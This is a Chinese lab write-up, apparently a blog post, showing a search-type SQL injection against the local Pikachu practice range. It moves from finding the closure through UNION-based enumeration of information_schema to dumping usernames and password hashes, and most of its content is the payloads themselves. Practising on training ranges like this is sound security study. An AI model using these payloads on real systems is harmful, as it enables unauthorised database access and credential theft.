---
title: Pikachu SQL 注入（搜索型）
date: 2026-12-06 00:40:00
tags:
  - Pikachu
  - SQL注入
  - 搜索型注入
  - union
categories:
  - 网络渗透
  - Pikachu实验
  - SQL注入
---

## 1. 找闭合方式

输入：

```
1'
```

{% asset_img 01.png %}
*图 1　输入单引号后报错*

让语法合法：

```
%'-- -
```

{% asset_img 02.png %}
*图 2　用 `%'` 闭合，语法恢复*

## 2. 确认能控制条件

```
%' or 1=1-- -
```

{% asset_img 03.png %}
*图 3　`or 1=1` 返回全部记录*

对照：

```
%' or 1=2-- -
```

{% asset_img 04.png %}
*图 4　`or 1=2` 条件不成立*

## 3. 量列数

依次输入：

```
vince%' order by 1-- -
```

{% asset_img 05.png %}
*图 5　order by 1*

```
vince%' order by 2-- -
```

{% asset_img 06.png %}
*图 6　order by 2*

```
vince%' order by 3-- -
```

{% asset_img 07.png %}
*图 7　order by 3*

```
vince%' order by 4-- -
```

{% asset_img 08.png %}
*图 8　order by 4 报错*

有 3 列。

## 4. 找回显位

```
vince%' union select 1,2,3-- -
```

{% asset_img 09.png %}
*图 9　三个位置都回显*

## 5. 拿表名、列名

确认环境。

身份：

```
vince%' union select 1,2,database()-- -
```

{% asset_img 10.png %}
*图 10　database() 返回 pikachu*

版本：

```
vince%' union select 1,2,version()-- -
```

{% asset_img 11.png %}
*图 11　version() 返回 MySQL 版本*

权限：

```
vince%' union select 1,2,user()-- -
```

{% asset_img 12.png %}
*图 12　user() 返回当前数据库用户*

拿表名：

```
vince' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()-- -
```

{% asset_img 13.png %}
*图 13　当前库里的所有表名*

表名：`users`。

拿列名（`users` 的）：

```
vince' union select 1,2,group_concat(column_name) from information_schema.columns where table_name='users' and table_schema=database()-- -
```

{% asset_img 14.png %}
*图 14　users 表的列名*

## 6. 换出数据

```
vince' union select id,username,password from users-- -
```

{% asset_img 15.png %}
*图 15　直接取出 id、用户名和密码哈希*

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
